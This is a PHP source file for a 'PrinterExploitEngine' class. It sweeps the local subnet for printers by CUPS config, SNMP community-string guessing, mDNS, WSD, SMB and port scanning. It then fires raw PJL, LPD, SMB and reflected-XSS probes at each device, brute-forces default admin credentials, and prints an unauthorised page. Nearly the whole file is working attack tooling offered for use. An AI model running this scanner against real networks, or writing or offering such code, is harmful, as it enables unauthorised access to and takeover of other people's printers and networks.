<?php
class PrinterExploitEngine
{
    private $discoveredPrinters = [];
    private $currentTarget;
    private $exploitResults = [];

    // Main discovery and exploit method
    public function discoverAndExploit()
    {
        $this->scanNetworkForPrinters();

        if (!empty($this->discoveredPrinters)) {
            foreach ($this->discoveredPrinters as $printer) {
                $this->currentTarget = $printer['ip'];
                $this->exploitResults[$this->currentTarget] = [
                    'vulnerabilities' => $this->testAllVulnerabilities(),
                    'access' => $this->attemptAccess(),
                    'info' => $this->gatherPrinterInfo()
                ];
            }
            return $this->exploitResults;
        }

        return false;
    }

    // Comprehensive network scanning
    private function scanNetworkForPrinters()
    {
        // 1. Active CUPS printers (Linux/macOS)
        $this->detectCupsPrinters();

        // 2. SNMP discovery
        $this->snmpPrinterScan();

        // 3. mDNS/Bonjour discovery
        $this->mdnsDiscovery();

        // 4. WSD discovery (Windows)
        $this->wsdDiscovery();

        // 5. Port scanning (9100, 515, 631)
        $this->portScanPrinters();

        // 6. SMB discovery
        $this->smbDiscovery();

        // 7. IPP discovery
        $this->ippDiscovery();
    }

    private function detectCupsPrinters()
    {
        if (file_exists('/etc/cups/printers.conf')) {
            $cupsConfig = file_get_contents('/etc/cups/printers.conf');
            preg_match_all('/DeviceURI\s*(.*)/', $cupsConfig, $matches);

            foreach ($matches[1] as $uri) {
                if (preg_match('/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/', $uri, $ipMatch)) {
                    $this->addPrinter($ipMatch[1], 'CUPS', 'Discovered via CUPS configuration');
                }
            }
        }
    }

    private function snmpPrinterScan()
    {
        if (!function_exists('snmpget')) {
            error_log("SNMP functions not available - skipping SNMP scan");
            return;
        }

        $communityStrings = ['public', 'private', 'admin', 'read'];
        $printerOIDs = [
            '1.3.6.1.2.1.25.3.2.1.3.1',
            '1.3.6.1.2.1.43.5.1.1.16.1',
            '1.3.6.1.4.1.11.2.3.9.1'
        ];

        $subnet = $this->getLocalSubnet();
        if (!$subnet) return;

        for ($i = 1; $i <= 254; $i++) {
            $ip = "$subnet.$i";
            foreach ($communityStrings as $community) {
                foreach ($printerOIDs as $oid) {
                    $result = @snmpget($ip, $community, $oid, 100000, 1);
                    if ($result && !preg_match('/No Such Instance/', $result)) {
                        $this->addPrinter($ip, 'SNMP', trim($result));
                        break 2;
                    }
                }
            }
        }
    }

    private function mdnsDiscovery()
    {
        $commands = [
            'avahi-browse -rt _printer._tcp',
            'dns-sd -B _printer._tcp local'
        ];

        foreach ($commands as $cmd) {
            $output = @shell_exec("$cmd 2>&1");
            if (preg_match_all('/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/', $output, $matches)) {
                foreach ($matches[1] as $ip) {
                    if (filter_var($ip, FILTER_VALIDATE_IP)) {
                        $this->addPrinter($ip, 'mDNS', 'Discovered via mDNS/Bonjour');
                    }
                }
            }
        }
    }

    private function wsdDiscovery()
    {
        if (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN') {
            $wsd = @shell_exec('powershell -command "Get-WSDDevice | Select-Object -Property Address"');
            if (preg_match_all('/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/', $wsd, $matches)) {
                foreach ($matches[1] as $ip) {
                    $this->addPrinter($ip, 'WSD', 'Discovered via Web Services for Devices');
                }
            }
        }
    }

    private function portScanPrinters()
    {
        $ports = [9100, 515, 631, 9220, 80, 443];
        $subnet = $this->getLocalSubnet();
        if (!$subnet) return;

        for ($i = 1; $i <= 254; $i++) {
            $ip = "$subnet.$i";
            foreach ($ports as $port) {
                $sock = @fsockopen($ip, $port, $errno, $errstr, 0.5);
                if ($sock) {
                    fclose($sock);
                    $this->addPrinter($ip, 'PortScan', "Open port $port");
                    break;
                }
            }
        }
    }

    private function smbDiscovery()
    {
        if (function_exists('smbclient')) {
            $output = @shell_exec('smbclient -L localhost -N 2>&1');
            if (preg_match_all('/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/', $output, $matches)) {
                foreach ($matches[1] as $ip) {
                    $this->addPrinter($ip, 'SMB', 'Discovered via SMB shares');
                }
            }
        }
    }

    private function ippDiscovery()
    {
        $subnet = $this->getLocalSubnet();
        if (!$subnet) return;

        for ($i = 1; $i <= 254; $i++) {
            $ip = "$subnet.$i";
            $response = @file_get_contents("http://$ip:631/", false, stream_context_create([
                'http' => ['timeout' => 1]
            ]));

            if ($response && strpos($response, 'IPP') !== false) {
                $this->addPrinter($ip, 'IPP', 'Internet Printing Protocol');
            }
        }
    }

    private function testAllVulnerabilities()
    {
        return [
            'jetdirect' => $this->testJetDirectVulns(),
            'ipp' => $this->testIPPVulns(),
            'lpd' => $this->testLPDVulns(),
            'smb' => $this->testSMBVulns(),
            'xss' => $this->testXSSVulns(),
            'creds' => $this->testDefaultCredentials()
        ];
    }

    private function testJetDirectVulns()
    {
        $payload = "\x1B%-12345X@PJL\r\n@PJL INFO STATUS\r\n";
        $response = $this->sendRawPayload($this->currentTarget, 9100, $payload);

        if ($response && strpos($response, 'READY') !== false) {
            return [
                'status' => 'VULNERABLE',
                'details' => 'PJL commands accepted',
                'exploit' => 'Can execute arbitrary PJL commands'
            ];
        }
        return ['status' => 'UNKNOWN'];
    }

    private function testIPPVulns()
    {
        $payload = 'POST / HTTP/1.1\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n';
        $response = $this->sendRawPayload($this->currentTarget, 631, $payload);

        if ($response && strpos($response, '200 OK') !== false) {
            return [
                'status' => 'POTENTIAL',
                'details' => 'IPP service exposed',
                'exploit' => 'Possible IPP buffer overflow'
            ];
        }
        return ['status' => 'UNKNOWN'];
    }

    private function testLPDVulns()
    {
        $sock = @fsockopen($this->currentTarget, 515, $errno, $errstr, 1);
        if ($sock) {
            fwrite($sock, "\x02root\n"); // Try root queue
            $response = fread($sock, 1024);
            fclose($sock);

            if ($response && strpos($response, "\x00") === 0) {
                return [
                    'status' => 'VULNERABLE',
                    'details' => 'LPD service accepts jobs',
                    'exploit' => 'Possible LPD command injection'
                ];
            }
        }
        return ['status' => 'UNKNOWN'];
    }

    private function testSMBVulns()
    {
        if (function_exists('smbclient')) {
            $output = @shell_exec("smbclient //{$this->currentTarget}/print\$ -N -c 'ls' 2>&1");
            if (strpos($output, 'NT_STATUS_ACCESS_DENIED') === false) {
                return [
                    'status' => 'POTENTIAL',
                    'details' => 'SMB share accessible',
                    'exploit' => 'Possible SMB relay attack'
                ];
            }
        }
        return ['status' => 'UNKNOWN'];
    }

    private function testXSSVulns()
    {
        $payload = "<script>
                alert('XSS')
            </script>";
        $response = @file_get_contents("http://{$this->currentTarget}/?test=$payload", false, stream_context_create([
            'http' => ['timeout' => 2]
        ]));

        if ($response && strpos($response, $payload) !== false) {
            return [
                'status' => 'VULNERABLE',
                'details' => 'XSS possible',
                'exploit' => 'Web interface vulnerable to XSS'
            ];
        }
        return ['status' => 'UNKNOWN'];
    }

    private function testDefaultCredentials()
    {
        $commonCreds = [
            'admin:admin',
            'admin:password',
            'root:root',
            'root:password',
            'administrator:'
        ];

        foreach ($commonCreds as $cred) {
            list($user, $pass) = explode(':', $cred);
            $context = stream_context_create([
                'http' => [
                    'header' => "Authorization: Basic " . base64_encode("$user:$pass")
                ]
            ]);

            $response = @file_get_contents("http://{$this->currentTarget}/", false, $context);
            if ($response && strpos($response, '401 Unauthorized') === false) {
                return [
                    'status' => 'VULNERABLE',
                    'details' => "Default credentials: $user:$pass",
                    'exploit' => 'Full administrative access'
                ];
            }
        }
        return ['status' => 'UNKNOWN'];
    }

    private function attemptAccess()
    {
        // Try to print test page
        if ($this->printTestPage()) {
            return ['print' => 'SUCCESS'];
        }

        // Try to access web interface
        if ($this->checkWebInterface()) {
            return ['web' => 'ACCESSIBLE'];
        }

        return ['access' => 'DENIED'];
    }

    private function printTestPage()
    {
        $testPage = <<<PJL
                \x1B%-12345X@PJL
                @PJL JOB
                @PJL RDYMSG DISPLAY="Exploit Test"
                @PJL COMMENT This is a test page from security scan
                @PJL USTATUSOFF
                @PJL ENTER LANGUAGE=PCL
                \033E
                \033&l1T
                \033&l0O
                \033&l0E
                \033*p0x0Y
                \033*t150R
                \033*r0F
                \033*rA
                \033*c1500T
                \033&a20R
                \033&a50C
                \033(8U
                \033(s1p10v0s0b3T
                Security Test Page
                \033E
                \x1B%-12345X
                PJL;

        return $this->sendRawPayload($this->currentTarget, 9100, $testPage);
    }

    private function checkWebInterface()
    {
        $response = @file_get_contents("http://{$this->currentTarget}/", false, stream_context_create([
            'http' => ['timeout' => 2]
        ]));
        return $response !== false;
    }

    private function gatherPrinterInfo()
    {
        $info = [];

        // Get printer name via SNMP
        $name = @snmpget($this->currentTarget, 'public', '1.3.6.1.2.1.1.5.0', 100000, 1);
        if ($name) $info['name'] = trim(str_replace('STRING: ', '', $name));

        // Get printer model via HTTP
        $web = @file_get_contents("http://{$this->currentTarget}/", false, stream_context_create([
            'http' => ['timeout' => 2]
        ]));
        if ($web && preg_match('/<title>(.*?)<\ /title>/', $web, $match)) {
            $info['model'] = $match[1];
        }

        return $info;
    }

    private function sendRawPayload($ip, $port, $payload)
    {
        $sock = @fsockopen($ip, $port, $errno, $errstr, 2);
        if (!$sock) return false;

        fwrite($sock, $payload);
        $response = '';
        while (!feof($sock)) {
            $response .= fread($sock, 1024);
        }
        fclose($sock);

        return $response;
    }

    private function addPrinter($ip, $method, $details)
    {
        if (!isset($this->discoveredPrinters[$ip])) {
            $this->discoveredPrinters[$ip] = [
                'ip' => $ip,
                'discovery_method' => $method,
                'discovery_details' => $details,
                'timestamp' => time()
            ];
        }
    }

    private function getLocalSubnet()
    {
        $localIp = gethostbyname(gethostname());
        if (filter_var($localIp, FILTER_VALIDATE_IP)) {
            $parts = explode('.', $localIp);
            if (count($parts) === 4) {
                return "$parts[0].$parts[1].$parts[2]";
            }
        }
        return false;
    }
}
